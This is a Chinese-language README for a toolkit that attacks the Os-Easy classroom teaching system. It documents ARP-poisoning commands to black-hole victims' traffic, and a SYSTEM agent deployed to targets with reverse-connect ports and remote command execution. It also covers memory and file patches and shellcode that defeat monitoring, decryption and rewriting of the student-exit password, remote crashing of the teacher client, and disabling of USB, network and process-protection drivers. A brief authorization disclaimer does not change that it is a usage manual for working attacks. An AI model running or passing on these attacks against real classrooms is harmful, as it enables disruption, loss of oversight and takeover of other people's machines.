# OsEasy-ToolKit

Os-Easy 多媒体教学系统的协议研究与资产自检工具集：协议分析与本机资产自检能力按分层、解耦
的多模块结构组织，同一套业务逻辑同时提供 GUI 与 CLI 两种运行方式。

> 仅用于自有或已获书面授权的资产。涉及 ARP 投毒、SYSTEM Agent、远程命令等
> 攻击性能力，使用前请确认授权边界与法律法规。

- Python 3.8+，默认仅用标准库
- GUI：tkinter + ttk（Windows 优先 vista，其它平台自动回退 clam/default）
- 可选依赖：Pillow（真实截屏）、root（ARP / netns）；**抓包不需要 tshark/Npcap**（纯标准库）

> **阅读约定**：文中「本机」指运行本工具的机器；在「未在本环境验证」类段落中，「本环境」与
> 「本机」指本文档的验证环境（Linux + xvfb + Python 3.x，无 Windows 主机）；「目标机」指被
> 操作的远端主机；「机房」指部署该教学系统的实际教室环境。标注未验的条目需在 Windows 真机复核。

## 1. 架构

    OsEasy-ToolKit/
    ├── main.py                    # 唯一入口：无参=GUI，子命令=CLI，--version/--selftest
    ├── run_gui.py                 # 兼容壳（已弃用，转调 main.py）
    ├── pyproject.toml             # 打包/入口点（oseasy, oseasy-gui）
    ├── oseasy_toolkit/
    │   ├── config/                # 第 0 层：全部可配置的「值」都住这里（见 §61）
    │   │   ├── app_info.py        #   名称/标题/版本/版本日期/作者/免责声明（版本号唯一来源）
    │   │   ├── oseasy.py          #   厂商事实：安装目录候选/文件名/服务名/设备路径
    │   │   ├── ui.py              #   窗口尺寸/配色/字体/主题优先级/状态栏与快捷键文案
    │   │   ├── tooltips.py        #   所有控件的悬停说明 + 页签/分组/兜底说明
    │   │   ├── timings.py         #   可调间隔的出厂默认值（运行时可改的值在 prefs.json）
    │   │   ├── limits.py          #   一次性动作的超时/行数/截断长度
    │   │   └── paths.py           #   日志/输出/缓存目录名与环境变量名
    │   ├── app/                   # 装配层：唯一允许 tkinter / print 的层
    │   │   ├── cli/               #   parser net netcfg shared common
    │   │   │                      #   teacher9003 teacherfind patch agent capture
    │   │   ├── gui/
    │   │   │   ├── app.py         #   应用外壳（组装下面五个子包）
    │   │   │   ├── constants.py   #   把 config 的值接到 GUI（标题/尺寸/快捷键 + TAB_SPECS）
    │   │   │   ├── shell/         #   window notebook menu statusbar hints(悬停说明)
    │   │   │   │                  #   actions launch shutdown watchdog diagnose
    │   │   │   ├── style/theme.py #   vista → clam 回退
    │   │   │   ├── common/        #   widgets(日志面板/表单/后台队列/save_text_dialog)
    │   │   │   │                  #   popup_menu(Win32 原生右键) picker(教师机 IP) interval(可调间隔)
    │   │   │   ├── dialog/        #   scan(局域网扫描) probe(探测)
    │   │   │   └── pages/         #   每个功能页一个模块（外层共 11 个页签）
    │   │   │       ├── teacher.py student.py base_udp.py liss8045.py arp.py
    │   │   │       ├── capture.py advanced.py other.py
    │   │   │       ├── unlock/          # tab(十个动作分四组) 见 §15
    │   │   │       ├── mmpc9030/        # tab(9030 页) pane(命令页)
    │   │   │       │   └── agent/       # tab(外壳) cmd(命令终端) files(文件浏览) log(会话日志)
    │   │   │       ├── patch/           # tab(总控) files(文件方案) memory(内存补丁)
    │   │   │       │   └── tools/       # backup broadcast fake_screen files_io
    │   │   │       └── oseasy_config/   # 页内两个子页，一个子页一个文件
    │   │   │           ├── tab.py        #   容器：安装目录 + Notebook + 共用日志
    │   │   │           ├── core_config.py#   子页「配置」：11 键 + 学生端密码 + 保存
    │   │   │           ├── service.py    #   子页「服务」：MMPC 服务/角色/结束进程
    │   │   │           ├── network.py    #   「网络」：自动检测/手动设置 两行互斥单选
    │   │   │           ├── form.py       #   其余分组：按 schema 生成控件
    │   │   │           └── password.py   #   学生端密码控件（流程在 features/oseasy_config/passwd.py）
    │   │   └── selftest.py        #   CLI 与 GUI 共用的结构自检
    │   ├── features/              # 功能域：会话对象与流程（回调日志，不碰 tkinter）
    │   │   │                      # **按需导入**：本包不做 eager import，请写
    │   │   │                      #   from oseasy_toolkit.features.<包> import <模块>
    │   │   ├── proto9003/         #   teacher student zero_file（9003 协议族）
    │   │   ├── udp/               #   mmpc9030 lisshelper（UDP 命令族）
    │   │   ├── discovery/         #   facade arp arp_lab teacher_finder scan_cache
    │   │   ├── scan/              #   networks probe scan
    │   │   ├── screencast/        #   live(组播收流 + 本地 HTTP) player(ffmpeg 起停)
    │   │   ├── agent/             #   session listener probe script_server client
    │   │   │                      #   templates(PS) templates_py(Python) paths
    │   │   ├── capture/           #   live(抓包引擎) decoders uploader
    │   │   ├── crash/             #   engine(崩溃/稳定性实验)
    │   │   ├── patch/             #   tables pe crypto engine verify broadcast runtime_unlock
    │   │   │                      #   procwatch report_export memory memory_patch shellcode winapi
    │   │   ├── oseasy_config/     #   conf schema apply passwd service
    │   │   │                      #   （学生端配置键表 / 写盘 / 密码读写 / MMPC 服务控制）
    │   │   ├── unlock/            #   actions(执行器+体检) engine(键盘循环节奏)
    │   │   └── preferences/       #   settings(跨会话偏好) timing(可调间隔)
    │   ├── domain/                # 业务模型：纯逻辑，无 IO
    │   │   ├── commands/          #   mmpc9030(19 命令) lisshelper8045(6 命令) commands9003
    │   │   ├── castproto.py       #   组播分片解析 / 重组 / MPEG-TS 封装
    │   │   ├── crashpayload.py    #   崩溃载荷构造
    │   │   ├── unlock_plan.py      #   解锁动作注册表（分组/顺序/默认勾选）
    │   │   ├── netplan.py         #   本机 IP 变更方案
    │   │   └── payloads.py        #   字段转换/报文构造/校验（9030 与 8045 共用）
    │   ├── core/                  # 纯函数与传输（值从 config 取，这里只留判断逻辑）
    │   │   ├── protocol.py        #   9003 帧/payload/TLV（含协议库构造器）
    │   │   ├── net.py             #   目标与网段解析
    │   │   ├── transport.py       #   UDP 总线（单发/并发/回包早退/广播）
    │   │   ├── ports.py           #   Os-Easy 端口表（唯一来源）
    │   │   ├── limits.py          #   单包上限（9030=1023 / 8045=1024，唯一来源）
    │   │   ├── ospaths.py         #   安装目录探测（值在 config/oseasy.py，这里只判断存不存在）
    │   │   └── x86/emitter.py     #   x86 机器码发射器
    │   ├── platform/win/          # Windows 原语：process netcfg keyboard_unlock
    │   │                          #   desktop_unlock / netlimit_ctl / usbflt_ctl
    │   │                          #   procfw_ctl / scm / drv_ctl / netinfo / arp_l2
    │   ├── reporting/             # 表现辅助：log(回调日志) / tables(表格渲染)
    │   ├── regress/               # runner(编排) observers(Win32 观测) cases mmpc_regress
    │   └── version.py             # 兼容壳：re-export config/app_info.py 的 VERSION
    ├── tests/
    │   ├── smoke.py               # 81 项端到端自检（静态检查 / 分层守卫 / CLI 端到端）
    │   ├── gui_smoke.py           # GUI 交互冒烟（需 DISPLAY）
    │   └── fixtures/fake_agent.py # 假 Agent 测试替身
    ├── tools/
    │   ├── arch_check.py          # 分层/循环依赖守卫（自检里跑 --strict）
    │   ├── check_undefined.py     # 「用了但没定义」的全局名（专抓漏 import）
    │   ├── ci_mem_patch_check.py  # Windows CI 内存补丁校验
    │   ├── export_ci_spec.py      # 导出 CI 规格
    │   └── dev/shot_*.py          # 开发用截图脚本（一页一张，见 §33）
    ├── scripts/
    │   ├── package.py             # 双包打包（latest 仅运行代码 / 带版本号完整包）
    │   ├── shots.py               # 批量重拍 20 张 + 指纹校验（--check）
    │   └── ci/
    └── docs/
        ├── ARCHITECTURE.md        # 分层与模块边界的详细说明
        ├── analysis/              # 落地规格（9030 命令矩阵、OsEasy 配置工具等）
        └── screenshot-*.png       # 20 张界面图（由 scripts/shots.py 生成与校验）

分层与解耦规则（由 tools/arch_check.py 强制，smoke 里跑 --strict）：

1. **五级单向依赖**（tools/arch_check.py 的 LAYERS）：core(0) < domain(1) < platform/reporting(2)
   < features/regress(3) < app(4)。7 个顶层包映射到 5 个层号，只允许向更低层 import，
   另有 EXTRA_FORBID 的额外禁向（如 reporting 不得依赖 platform）。
2. tkinter 只允许出现在 app/；print 只允许出现在 app/（其余层一律用 reporting/log.py 的回调日志）。
3. 一个模块被拆分后，**原路径保留 facade**（re-export），调用点不感知内部结构；
   因此重排/拆分不会外溢成大规模改动。
4. 补丁三分：数据（features/patch/tables.py）、流程（memory_patch/fake_screen/engine）、
   平台原语（platform/win/process.py、core/x86/emitter.py）。
5. 协议事实集中在 core/protocol.py（唯一基表）；命令元数据在 domain/commands/，
   字段转换/报文构造/序列化/长度校验在 domain/payloads.py，单包字节上限在 core/limits.py。
   业务层只调用 domain/core，不再各自写数字或自己拼 JSON。
6. 唯一入口 main.py；python3 -m oseasy_toolkit 与 run_gui.py 保持兼容。
7. 不写死主机路径；扫描缓存目录可用环境变量 OSEASY_CACHE_DIR 覆盖。
8. Win32 进程表/镜像路径枚举只有 platform/win/process.py 一份实现；
   regress/observers.py 的 procs()/image_paths() 只是委托，回归与补丁共用同一份绑定。
9. 探测参数（端口等）不得写进证据键：端口号从结果里的 ports 取，
   避免换个端口就让证据链/说明文字失效。
10. `features/` 各子包**不做 package 级 eager import**（见 features/__init__.py 的说明）：
    一次 eager 导入会把 ctypes/winapi 全拉起来。调用方写 `from ...features.<包> import <模块>`；
    旧路径（`features.mmpc9030` 等）已迁移，1.12.5 起的对应关系见 §20。

## 2. 功能与迁移对照

> 本节记录的是「早期原型脚本 → 本项目模块」的最初整合，路径按当时的位置书写。
> 1.12.5 做过一次目录重构，部分模块换了位置，新路径见 §20 的对照表。

| 原文件 | 现位置 | 说明 |
|---|---|---|
| oseasy_9003_proto.py | core/protocol.py | 帧/命令/payload/TLV 全量迁入 |
| tools/fake_teacher_9003.py + fake_teacher_gui.py | features/teacher.py + app/gui/tabs_9003.py | 两套实现合一，保留抓包逐字节载荷 |
| tools/fake_student_9003.py + fake_student_gui.py | features/student.py | 身份/心跳/0x57 应答/策略/截屏/9100 |
| tools/zero_file_cmd_9003.py | features/zero_file.py | 0x0D + HTTP/SMB 回传 |
| tools/mmpc9030_gui.py 与 .bak | domain/commands/mmpc9030.py + features/mmpc9030.py | 19 条命令、批量、回包 |
| tools/mmpc9030_rce_demo.py 与 _rce_gui.py | features/mmpc9030.py（Agent 部分） | 投放、反连、截图/文件/命令 |
| tools/mmpc_regress.py | regress/mmpc_regress.py | 19 条全回归 |
| lisshelper8045_probe.py + tools/lisshelper8045_gui.py | features/lisshelper.py | 6 条命令 + 探针 + 判定 |
| tools/arp_teacher_poison.py | features/arp.py | 改为原始套接字，不再依赖 scapy |
| tools/arp_lab_test.py | features/arp_lab.py | netns 实验原样保留 |
| OsEasyPatchTool.py 与 outputs/patchtool/* | features/patch/* | 方案/内存/扩展目标/密码/假截图 |
| tools/patch_broadcast_window.py | features/patch/broadcast.py | B/C/E 方案与逐点校验 |
| tools/pcap_oseasy.py | ~~features/capture/pcap.py~~ | 离线 pcap 解析器：v1.5.0 **已移除**（现场抓不到包，事后解析无实用价值），改为实时抓包 |

功能覆盖：

- 9003：帧编解码、握手（24/116/11/111/28/45）、策略 500、黑屏/文本/键盘锁/配置、
  远程命令 0x0D、路径查询 0x58、心跳、屏幕 JPEG、7777 广播、脚本 plan、
  自定义帧、文件分发 TLV。
- 9030：19 条命令（单项/批量/回包）、5 个预设组合（含停止网络管控）、SYSTEM Agent
  （目标端可选 PowerShell 或 Python 3.8 模式）
  （投放、信息、目录、截图、上传/下载、命令执行、增删改复制）、全命令回归。
- 8045：6 条命令、回包契约判定、探针（监听者/进程快照/副作用/结果导出）。
- 补丁：3 个文件方案、9 条内存 patch、10 个扩展目标、MMPC 文件 patch、
  密码读取/写入（自动重签）、USB/网络解锁、假截图 shellcode（**默认禁用**，见 §12 已知限制）、
  广播窗口化、离线校验。
- ARP：投毒/恢复、dry-run、netns 三段实验。
- 发现：本机网段识别、ICMP/TCP/9030/8045 协议指纹、ARP 补 MAC、并发扫描、
  GUI 勾选后回填批量。
- 抓包：实时抓取 Os-Easy 端口流量，逐包识别 7777/7771/7778/8040/8002/8555/9003 等，
  raw 模式写标准 pcap（可用 Wireshark 复核）。

## 3. 运行

### GUI

    python3 main.py                 # 无参数即启动 GUI
    python3 main.py gui             # 显式
    python3 run_gui.py              # 兼容壳（已弃用，会提示改用 main.py）

    python3 main.py --version       # 版本
    python3 main.py --selftest      # 无显示环境下的结构自检

页签：9003 教师、9003 学生、9030 命令/Agent、8045 LissHelper、ARP 二层、
补丁、抓包、高级、解锁、其他（含本机 IP、广播画面直连）。状态栏显示主题与 Python 版本；退出会停掉运行中的服务。

### CLI 示例

    # 所有 CLI 子命令也可写成 python3 main.py <子命令>（同一份 argparse）
    # 9003：伪教师 + 握手 + 策略；伪学生
    python3 -m oseasy_toolkit teacher --listen 0.0.0.0:9003 --handshake --policy clear
    python3 -m oseasy_toolkit student --server 192.168.1.200:9003 --heartbeat 5

    # 9030 / 8045
    python3 -m oseasy_toolkit mmpc --type desktop-type --reply
    python3 -m oseasy_toolkit mmpc --type set-teaAndStu-ip --field teaIp=10.0.0.1 --field stuIp=10.0.0.2
    python3 -m oseasy_toolkit liss --probe
    python3 -m oseasy_toolkit mmpc-regress ./regress_out      # 仅 Windows

    # 补丁：先看状态，再应用/还原
    python3 -m oseasy_toolkit patch --dir "C:\Program Files (x86)\Os-Easy\os-easy multicast teaching system" --verify
    python3 -m oseasy_toolkit patch --dir ... --apply max_connect,stu_exit_pwd
    python3 -m oseasy_toolkit patch --dir ... --restore max_connect
    python3 -m oseasy_toolkit patch --dir ... --crypto-read --conf .../core.conf

    # 实时抓包（详见 §12）：免管理员收广播/组播 30 秒
    python3 -m oseasy_toolkit capture --mode listen -t 30 -o probe.log
    # 管理员身份抓本机全部进出流量并写 pcap
    python3 -m oseasy_toolkit capture --mode raw -t 60 -o os-easy.pcap
    # 只抓指定端口
    python3 -m oseasy_toolkit capture --ports 7777,8040-8045 -t 30

### 打包交付

一条命令产出两种 zip（自动排除缓存/备份/dist 自身）：

    python3 scripts/package.py              # 两种都生成
    python3 scripts/package.py --list       # 只列出完整包的文件
    python3 scripts/package.py --list-core  # 只列出精简包的文件
    python3 scripts/package.py --no-latest  # 只出带版本号的完整包
    python3 scripts/package.py --out /tmp/x.zip

| 产物 | 内容 | 用途 |
|---|---|---|
| `OsEasy-ToolKit-v<版本>-<时间戳>.zip` | 源码 + 文档 + 测试 + 工具脚本（约 1.9 MB） | 归档、交付留痕、给别人看实现 |
| `OsEasy-ToolKit-latest.zip` | **只放运行所需代码**：`oseasy_toolkit/` + `main.py` + `run_gui.py` + `pyproject.toml` + `BUILD-INFO.txt`（约 390 KB） | 日常拷到机器上直接跑 |
| `*.zip.sha256` | SHA256 校验文件（`sha256sum -c` 可直接验） | 校验 |

`latest` 刻意不含 `docs/`（截图很占地方）、`tests/`、`tools/`、`scripts/`、`README.md`；
要文档和自检脚本请用带版本号的那份。两种包都带 `BUILD-INFO.txt`（标注包类型、版本、
打包时间、文件数与入口），包内顶层目录都是 `OsEasy-ToolKit/`。

## 4. 界面总览（按页签顺序，每页一图）

> 顺序 = 窗口里页签从左到右；**页内嵌套的子页签排在该页下面**，并标「子页签」。
> 截图全部由 `tools/dev/shot_*.py` 在 xvfb 下按当前版本生成（`python3 scripts/shots.py`），
> 不是历史遗留图；改了界面没重拍，`tests/smoke.py` 会直接失败（见 §33）。
> 主题为 Linux clam；Windows 上自动使用 vista，控件布局一致。

目录：9003 教师 → 9003 学生 → 9030 命令/Agent → 8045 LissHelper → ARP 二层 → 补丁 →
OsEasy 配置 → 抓包 → 高级 → 解锁 → 其他，最后附扫描对话框。

### 4.1 9003 教师

服务端参数 + 快捷命令 + 自定义帧。心跳 / 握手 / 广播三个间隔就在各自功能旁边，启动时记住。

![9003 教师](docs/screenshot-teacher.png)

### 4.2 9003 学生

连教师端的长连接：服务器、本机身份（IP/用户/机器名/MAC）、座位号、心跳、JPEG 路径；
「已收命令」表按 cmd / name / count 汇总，右侧是日志。下排是 **9100 文件接收**（目录可改、
可起停）和**重连间隔**（就地可调，默认 600 ms）。「允许执行 0x0D 命令」默认关闭 —— 打开后
学生会真的执行教师端下发的程序。

![9003 学生](docs/screenshot-student.png)

### 4.3 9030 命令/Agent

外层页签里还有两个子页签：`9030 命令` 与 `SYSTEM Agent`；后者内部再分三页（详见 §8）。

#### 子页签：9030 命令

左：目标/批量 + 扫描入口 + 19 条命令表；中：预设组合 → 参数（含该命令的**发送方与触发条件**）
→ 报文正文；右：发送报文 + 日志。
批量只用于无状态 UDP（见 §5）。

![9030](docs/screenshot-9030.png)

#### 子页签：SYSTEM Agent（多个目标 + 每个目标一套工作区）

投放条：目标、端口（自动/脚本HTTP/反连）、目标端模式（Python / PowerShell）、解释器、出口、
「已获授权」勾选 —— 未勾选不会投放。

**一次可以投多台，互不打断**：每台在左侧「已连接目标」里各占一行（目标 · 状态 · 脚本/反连
端口），点哪行右侧就换成哪台的工作区，其余目标保持在线。每台机器有自己的终端/文件浏览
页签、自己的会话日志与传输进度。

**① 信息概览**（1.28.3 起的默认页，固定第一个、不可关闭）：连上目标后自动读取主机名、
登录身份、会话 ID、操作系统与当前目录，并把本次连接的目标地址、两个端口、本机地址、
上线时刻摆在右边。不再默认开一个黑底空终端。

![Agent 信息概览](docs/screenshot-agent.png)

**② 文件窗格**：双击进入/下载、自动带出大小、上传到当前目录、传输进度。

![Agent 文件窗格](docs/screenshot-agent-files.png)

**③ 命令终端 + 会话日志**：页签栏末尾的 ＋ 新建终端或文件窗格，每个页签文字右侧的 ✕ 关掉它；
会话日志在下方常驻，握手/命令/传输逐条留痕（截图里是一次完整假会话：上线 → 命令 → 列目录）。

![Agent 命令终端与会话日志](docs/screenshot-agent-log.png)

**④ 多目标并存**（1.28.0）：左侧两台同时「已连接」，端口各自独立（8080/4444 与 8081/4445），
右侧是当前选中那台的工作区（页签集合、计数器、日志各归各的）。

![Agent 多目标并存](docs/screenshot-agent-multi.png)

### 4.4 8045 LissHelper

与 9030 同一套版式：左：目标/批量 + 扫描入口 + 命令表；中：参数 → 报文正文；右：发送报文 + 日志。

![8045](docs/screenshot-8045.png)

### 4.5 ARP 二层

发的是**二层原始帧**：Linux 走 AF_PACKET（需 root）；Windows 没有 AF_PACKET，只能借系统里
已装的 Npcap 驱动（`wpcap.dll`，需管理员）。两者都不需要装任何 Python 第三方包。
页面顶部的「① 环境检查」直接显示当前是否可用；不能用就把执行按钮全灰，并在旁边写明原因。

#### 它到底在做什么（先看这段，不然一定误用）

它只做一件事：**让某台机器把某个 IP 解析成本机 MAC**。发出的帧只有这一种：

```
以太头  dst=受害机MAC  src=本机MAC  type=0x0806
ARP     op=2(reply)  sha=本机MAC  spa=<要冒充的 IP>  tha=受害机MAC  tpa=受害机IP
```

42 字节、**单向** —— 只骗受害机，不骗对方。发出去之后，受害机发往那个 IP 的帧在二层投递到本机；
本机内核发现「目的 IP 不是本机」，且 `ip_forward` 默认关闭 → **直接丢弃**。代码里没有转发、没有 NAT、
没有伪装（`arp_lab.py` 里那句 `ip_forward=0` 正是为了在实验网段里制造黑洞）。

所以它的语义是 **黑洞，不是中间人**。唯一例外是「中间人」场景：显式打开内核转发（仅 Linux），
进本机的包才会被转出去；即使如此本页也**不解析内容** —— 要看内容去「抓包」页。

#### ② 要做什么：五种场景

| 场景 | 冒充谁 | 效果 | 恢复时注意 |
|---|---|---|---|
| **只让它断外网** | 它的网关 | 出网全断；同网段互 ping 仍通 | 一个方向 |
| **上下行都断（更彻底）** | 网关 + 反向冒充受害机 | 上下行都不通；对方看网关「还在」，只是不回包 | **两**个方向都要恢复 |
| **只让它连不上教师机** | 教师机 | 教学系统广播/点名/下发全断，上网正常 | 一个方向 |
| **冒充任意 IP** | 自定 | 发往该 IP 的流量进本机后被丢弃 | 一个方向 |
| **中间人（仅 Linux）** | 网关 + 反向 | 流量经本机转发，不断网 | 两个方向 + 关回转发 |

选完场景，下方立刻给出「需要什么 / 影响谁 / 怎么收尾」，并且**只显示该场景需要的输入行** ——
不需要的框不会出现，省得填了一堆却不知道哪个才是关键。

#### ③ 选目标：能自动取的不让人手抄

| 项 | 怎么来的 |
|---|---|
| **网卡** | 自动列出并显示 MAC / IP / 前缀 / 网关，默认选默认路由那块 |
| **受害机** | 进页面就读邻居表；点「**扫描网段**」主动发 ARP 请求把整段活机器问出来（1~2 秒）；**可多选**，带全选 / 全不选 |
| **网关** | 从默认路由自动填 IP，再从邻居表补 MAC（双向与中间人必须要它） |
| **教师机 IP** | 「从 7777 发现」直接抓教师端广播，同网段时 MAC 一起补上 |
| **高级参数** | 手工 MAC 覆盖、间隔、次数（`0` = 一直发到点「停止」）—— 默认折叠 |

网关**不会**出现在受害机列表里：它是「被冒充的对象」，不是「要断网的人」；双向场景已经自动
为它生成反向方向。

#### ④ 执行与收尾

`试运行（只构造帧）` → `开始投毒` → `停止` → `恢复`。默认勾选「**停止后自动恢复**」，
关窗口时也会兜底恢复一次 —— 忘了点恢复、把整间机房留在断网状态，是这类工具最容易造成的伤害。

进度行显示已发帧数 / 轮次 / 用时；计划预览在按钮**上方**，点之前就能看到「会发生什么、影响几台」。

![ARP 二层](docs/screenshot-arp.png)

切到「上下行都断」，需要填的东西、方向数、下方说明都会跟着变：

![ARP 二层 · 双向](docs/screenshot-arp-both.png)

#### 什么情况下会「点了没反应」

这几条不是免责声明，是排障清单 —— 命中任何一条，ARP 投毒在这个环境里就是不成立：

| 条件 | 说明 |
|---|---|
| 对端做过静态绑定 | `arp -s` / `netsh interface ipv4 add neighbors` 之后毒不动 |
| 跨 VLAN / 跨网段 / 经路由器 | 必须同一广播域 |
| 交换机开了 DAI + DHCP Snooping | 伪造帧被直接丢弃 |
| 无线 | 客户端隔离 + 802.11 保护，成功率明显低 |
| 对端走 IPv6 | ARP 无效，那要毒 NDP |
| 只发了几帧 | 投毒是**维持型**：停发后对方缓存过期就自动恢复 |

#### 命令行（与界面同一套判断）

```bash
python3 main.py arp env                                  # 体检：后端/网卡/网关/转发
python3 main.py arp scan --cidr 192.168.1.0/24           # 主动扫网段，拿 IP+MAC
python3 main.py arp poison --victim 192.168.1.9 --scene gateway
python3 main.py arp poison --victim 192.168.1.9,192.168.1.10 --scene both
python3 main.py arp restore --victim 192.168.1.9 --spoof 192.168.1.1
python3 main.py arp lab                                  # netns 链路复现实验
```

`poison` 默认持续发送、Ctrl-C 后**自动恢复**（`--no-restore` 可关掉），`--dry-run` 只打印帧。
刻意不给示例 IP：默认值对着不存在的地址发帧，报错会被误解成「对方没响应」。

#### Windows：没有 Npcap 时怎么办

「① 环境检查」右侧常驻两个按钮（后端已就绪时置灰并写明原因）：

| 按钮 | 做什么 | 要不要重启 |
|---|---|---|
| **跑官方安装器（/S 静默 · 装完即用，无需重启）** | 运行安装目录里的 Npcap 1.71 安装器（会弹 UAC） | **不用**（实测） |
| **撤销（删驱动服务）** | `sc stop` + `sc delete`，完全可逆 | 不用 |

> **为什么没有「解包免装」这个按钮了**：早期版本试过「从安装器里解出 `wpcap.dll` / `Packet.dll` /
> `NPCAP.sys`，复制 .sys 后 `sc create` + `sc start`」。在 CI 的 Windows runner 上实测：
> `CreateService` 成功、`StartService` 报 **error 31（设备无法工作）**。原因是 Npcap 是 NDIS **LWF**
> 驱动，必须经 INF 注册协议实例才会被绑定到网卡上，单靠服务注册起不来。所以这条路已从界面移除，
> 解包代码保留给诊断与测试用（它能证明安装器里躺着签过名的三件套）。

### 4.6 补丁

顶部是安装目录 + 体检摘要（共 N 项 · 可应用 · 已修改 · 文件缺失 · 异常）；下面 6 个子页签。
**文件 patch 与内存 patch 结构完全一致**：左表格 + 右「详情 / 日志」，日志由 `LogFanout`
投给所有页，内容始终一样。工具子页（备份/密码/假截图/广播窗口化）现在也各有自己的日志格。
逐条补丁的说明见 §7。

#### 子页签：内存 patch（默认）

运行时改进程内存，勾选即启用、取消即还原；每行有「进程状态」列（运行中会提示结束进程，
不是硬约束）。右侧详情列出每个写入点的 RVA 与「原字节 → 新字节」；工具条右侧是
「刷新状态 / 刷新间隔 / 自动 Patch」。

![补丁 · 内存 patch](docs/screenshot-patch-memory.png)

#### 子页签：文件 patch

改磁盘文件（先备份 `.bak`，可一键还原）。表 5 列：勾选 / 状态 / 进程状态 / 目标（类型 · 名称）/
涉及文件；筛选、搜索、全选反选在左，应用/还原（带选中计数）、备份全部回滚、导出报告靠右；
选中一行即可在右侧「只改这一条」直接应用或还原。

![补丁 · 文件 patch](docs/screenshot-patch.png)

#### 子页签：备份管理

列出安装目录下所有 `.bak`（大小、时间、原文件是否还在），可「回滚选中」（用备份覆盖原文件，
备份本身保留）或「删除选中备份」。

![补丁 · 备份管理](docs/screenshot-patch-backup.png)

（学生端密码已移到「OsEasy 配置」页 —— 它改的是配置，不是程序字节，见 §4.7。）

#### 子页签：假截图

把 `StudentLogic.dll` 的截图函数整体换成「读本地 32bpp BMP 上报」的 shellcode：文件模式（先备份）
或运行中进程模式。教师端看到的是固定画面，学生端其它功能不受影响。

![补丁 · 假截图](docs/screenshot-patch-fakescreen.png)

#### 子页签：广播窗口化

对 `MultiClient.exe` 打字节补丁，让屏幕广播变成普通窗口（方案 B / C / E）。输出到
`MultiClient.patched.exe`，**不改原文件**。与文件 patch 里那几条的关系见 §32。

![补丁 · 广播窗口化](docs/screenshot-patch-broadcast.png)

### 4.7 OsEasy 配置

改**学生端配置**（`<安装目录>/skin/core.conf`），逻辑对齐厂商官方配置工具
`MultiMediaConfigForTradition.exe`。页面分**两个子页**：

| 子页 | 内容 |
|---|---|
| **配置** | 11 个键（网络 / IP 协议 / 场景与筛选 / 行为管控 / 学生机界面）+ 学生端密码 |
| **服务** | MMPC 服务状态与重启、结束学生端进程、本机角色（都不是 core.conf 的键，是运行时动作） |

安装目录与日志是两个子页共用的。点「保存」后按键 ASCII 升序重写、重算 `/MD5/`、原子落盘并留 `core.conf.bak`。

「网络」组按官方做成**两行互斥单选**：第一行「自动检测 → 网络频道」（靠 7777 频道广播自动获取教师机地址），
第二行「手动设置 → 教师机地址」；**勾哪一行，另一行整体变灰** —— 因为保存时只写被选中那一半
（自动模式不写 `RemoteIp`、手动模式不动 `channel`），两边都能填就是骗人。`IP 协议` 恒写且与模式无关，
所以单独成一组、永远可编辑。

只读项（`/MD5/`、`LogLevel`、`ChannelSwith`）单列一行显示；`/ChannelSwith/ = 1` 时按官方行为在下方
亮出黄字「频道在当前环境，设置将不生效」，免得白改频道。

「网络频道」是带上下小控件的输入框（对应官方的 `up1`/`down1`）：点一下加/减 1，手输越界按官方行为
静默夹到 1–30，非数字留给校验报错（不默默改值）。

**服务子页**把两件**不属于 core.conf** 的运行时事实单独放：

- **本机角色** —— 读 `<安装目录>/TeaSide.ini [TeaSide] Flag`（1 = 教师端，其余 = 学生端），并写明
  「该标记只在 MMPC 服务启动时读一次」，因为这是最容易被误判的一点。
- **MMPC 服务** —— `sc query MMPC` 的状态；旁边是「重启 MMPC 服务」（`sc stop` → 等停止 → `sc start`，需管理员）。

**生效方式分两类**：core.conf 那 11 个键由学生端各进程在自身启动时读取 →「结束学生端进程」有效；
而**本机角色与 `Limit` 只在 MMPC 服务启动时被读一次** → 必须「重启 MMPC 服务」（结束进程会被 MMPC 守护重新拉起）。
两个按钮都要二次确认，且在非 Windows 上置灰。详见 §39。

下半部分是**学生端密码**（从补丁页搬来，原名「退出密码」——它在退出、卸载、修改受保护设置时
都要输入，只叫退出太窄）：**当前密码自动读取**并显示在只读框里（不用点按钮），
下面一行直接输入新密码，右侧「确认修改」在输入为空时置灰。算法 `Crypto++ Mash + DES-EDE2-CBC +
HMAC-SHA1`，passphrase 取自 `Student.exe`。它与官方配置工具无关 —— 逆向确认该工具完全不碰 `/Password/`。详见 §35。

![OsEasy 配置 ▸ 配置](docs/screenshot-oseasy-config.png)

![OsEasy 配置 ▸ 服务](docs/screenshot-oseasy-config-service.png)

### 4.8 抓包

listen 模式实测（截图里 7777 频道广播 / 7778 屏幕帧 / 8040 管控报文被逐包识别）：
端口与 IP 两个过滤维度独立、可叠加；上传默认开。能力边界见 §12。

![抓包](docs/screenshot-capture.png)

### 4.9 高级

远程崩溃教师端（一轮：解析目标 → 发帧 → 观察退出），以及「教师机 IP」这个全局能力，
供后续功能复用。参数与注意事项见 §14。

![高级](docs/screenshot-advanced.png)

### 4.10 解锁

十个解锁动作分四组：**输入与桌面**（键盘放行 / 清特殊键掩码 / 切回默认桌面解黑屏 / 清理残留 Kbd 别名）、**网络**（OeNetLimit 策略块整块清零）、**USB**（管控关闭 / 存储重枚举）、**服务与进阶**（停 ProcFireWall、停标反杀的两个驱动）。每行右侧一个 ✓/✗ 表示本机当前能不能做，顶部「刷新状态」重新体检。与「补丁」的区别是只改运行时状态、不动磁盘（见 §15）。

![解锁](docs/screenshot-unlock.png)

### 4.11 其他

座位号 → 自动填好 IP/掩码/网关/DNS 并给出解释与命令预览；「自动监听」下方是它自己的轮询间隔
与「画面停多久算结束」。另有广播画面直连（不走 ScreenRender，见 §16）。

![其他](docs/screenshot-other.png)

### 4.12 菜单与快捷键

窗口顶部两组菜单，六个入口：

| 菜单 | 项 | 作用 |
|---|---|---|
| 文件 | 保存全部日志 | 一次收走**所有页面**的日志打成 zip（内一页一个 `.log` + `index.txt`），不必逐页点保存 |
| | 打开日志目录 | 建好并打开 `logs/`（`<程序目录>/logs`） |
| | 退出 | 与点 × 一致：确认 → 逐页停服务 → 停后台泵 → 停看门狗 |
| 帮助 | 快捷键一览 | 直接读 `constants.SHORTCUTS` 这张表，不会和实际实现脱节 |
| | 诊断信息（可复制） | 版本 / Python 位数 / 系统 / 是否管理员 / 主题 / 解释器 / 工作目录 / 日志目录 + 十个解锁动作的可用性，带「复制全部」「保存为…」 |
| | 关于 | 版本、定位、授权声明 |

